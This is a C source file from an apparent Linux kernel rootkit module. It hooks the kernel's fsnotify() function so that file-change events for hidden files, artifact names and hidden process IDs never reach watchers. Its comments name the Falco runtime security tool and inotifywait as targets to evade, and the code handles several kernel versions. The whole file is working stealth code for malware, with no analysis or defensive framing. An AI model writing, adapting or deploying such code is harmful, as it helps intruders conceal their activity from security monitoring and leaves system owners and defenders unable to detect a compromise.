#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hiding_directory_def.h"
#include "../include/nch_str.h"
#include "../include/hidden_pids.h"
#include "../include/hiding_stat.h"

/*
 * fsnotify hook — suppress inotify/fanotify events for hidden files.
 *
 * fsnotify() is the single dispatch point for ALL filesystem notification
 * events (inotify, fanotify, dnotify).  Hooking it once covers all watchers
 * including Falco (fanotify FAN_OPEN_EXEC_PERM) and inotifywait (inotify).
 *
 * fsnotify is NOT a syscall — it uses normal C calling convention.
 * The hook must match the original signature exactly (not pt_regs):
 *   >= 5.9 : (__u32 mask, const void *data, int data_type, struct inode *dir,
 *             const struct qstr *file_name, struct inode *inode, u32 cookie)
 *   5.4..5.8: (struct inode *to_tell, __u32 mask, const void *data, int data_is,
 *             const struct qstr *name, u32 cookie)
 *   < 5.4  : same 6-arg shape with const unsigned char *name (void *data on
 *             4.4; const void *data on 3.10/4.17-5.3).
 */

#define NCH_FSNOTIFY_EVENT_PATH   1
#define NCH_FSNOTIFY_EVENT_INODE  2

/*
 * Check a kernel-space dentry/file name against suppression criteria.
 * Returns true if the notification event should be silently dropped.
 */
static notrace bool notify_name_hidden(const char *name)
{
    int i, pid;
    bool unlocked;

    if (!name)
        return false;

    /* fsnotify events can run while the caller holds filesystem locks, so
     * only the CACHED unlock state is safe here — nch_should_hide_name()
     * would call nch_unlock_probe() (filp_open/kernel_read) per event and
     * deadlocked early boot (lvm2/tmpfiles waiting on inotify). */
    unlocked = nch_unlock_cached_state();
    if (nch_is_artifact_name(name))
        return !unlocked;
    if (nch_is_zz_netcore(name))
        return !nch_zz_netcore_visible() && !unlocked;

    if (!unlocked) {
        for (i = 0; nch_patterns[i]; i++) {
            if (ci_contains(name, nch_patterns[i]))
                return true;
        }
    }

    if (kstrtoint(name, 10, &pid) < 0)
        return false;

    return is_hidden_pid(pid) || is_child_pid(pid) || pid_is_thread(pid);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,9,0)

static int (*orig_fsnotify)(__u32, const void *, int,
                            struct inode *, const struct qstr *,
                            struct inode *, u32);

static notrace int hook_fsnotify(__u32 mask, const void *data, int data_type,
                                 struct inode *dir,
                                 const struct qstr *file_name,
                                 struct inode *inode, u32 cookie)
{
    /* Fast path: most child-event notifications carry file_name. */
    if (file_name && notify_name_hidden(file_name->name))
        return 0;

    /* Fallback: when a direct inode watch fires (e.g. inotifywait on the
     * file itself), file_name is NULL but data carries the dentry/path. */
    if (!file_name && data) {
        const char *dname = NULL;

        if (data_type == NCH_FSNOTIFY_EVENT_PATH) {
            const struct path *p = data;
            if (p->dentry)
                dname = p->dentry->d_name.name;
        }
        /* FSNOTIFY_EVENT_INODE: struct inode*, no name available. */

        if (dname && notify_name_hidden(dname))
            return 0;
    }

    return orig_fsnotify(mask, data, data_type, dir, file_name,
                         inode, cookie);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("fsnotify", hook_fsnotify, &orig_fsnotify),
};
#else
static struct ftrace_hook hooks[0];
#endif

#else /* < 5.9: old six-argument fsnotify */

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)

#if LINUX_VERSION_CODE >= KERNEL_VERSION(5,4,0)
static int (*orig_fsnotify_old)(struct inode *, __u32, const void *, int,
                                const struct qstr *, u32);

static notrace int hook_fsnotify_old(struct inode *to_tell, __u32 mask,
                                     const void *data, int data_is,
                                     const struct qstr *name, u32 cookie)
{
    if (name && notify_name_hidden(name->name))
        return 0;
    if (!name && data && data_is == NCH_FSNOTIFY_EVENT_PATH) {
        const struct path *p = data;
        if (p->dentry && p->dentry->d_name.name &&
            notify_name_hidden(p->dentry->d_name.name))
            return 0;
    }
    return orig_fsnotify_old(to_tell, mask, data, data_is, name, cookie);
}
#else
static int (*orig_fsnotify_old)(struct inode *, __u32, const void *, int,
                                const unsigned char *, u32);

static notrace int hook_fsnotify_old(struct inode *to_tell, __u32 mask,
                                     const void *data, int data_is,
                                     const unsigned char *name, u32 cookie)
{
    if (name && notify_name_hidden((const char *)name))
        return 0;
    if (!name && data && data_is == NCH_FSNOTIFY_EVENT_PATH) {
        const struct path *p = data;
        if (p->dentry && p->dentry->d_name.name &&
            notify_name_hidden(p->dentry->d_name.name))
            return 0;
    }
    return orig_fsnotify_old(to_tell, mask, data, data_is, name, cookie);
}
#endif

static struct ftrace_hook hooks[] = {
    HOOK("fsnotify", hook_fsnotify_old, &orig_fsnotify_old),
};

#else /* < 4.17: kprobe pre_handler, direct C-ABI registers */

static notrace int hook_fsnotify_kp(struct pt_regs *regs)
{
    const char *name = (const char *)regs->r8;
    const void *data = (const void *)regs->dx;
    int data_is = (int)regs->cx;

    if (name && notify_name_hidden(name))
        return NCH_HIDE_ZERO;
    if (!name && data && data_is == NCH_FSNOTIFY_EVENT_PATH) {
        const struct path *p = data;
        if (p->dentry && p->dentry->d_name.name &&
            notify_name_hidden(p->dentry->d_name.name))
            return NCH_HIDE_ZERO;
    }
    return 0;
}

static struct ftrace_hook hooks[] = {
    HOOK("fsnotify", hook_fsnotify_kp, NULL),
};

#endif

#endif /* < 5.9 */

notrace int hiding_notify_init(void)
{
    /* Best-effort: fsnotify is internal and may be absent when
     * CONFIG_FSNOTIFY=n.  Never fail module load for this. */
    fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
    return 0;
}

notrace void hiding_notify_exit(void)
{
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
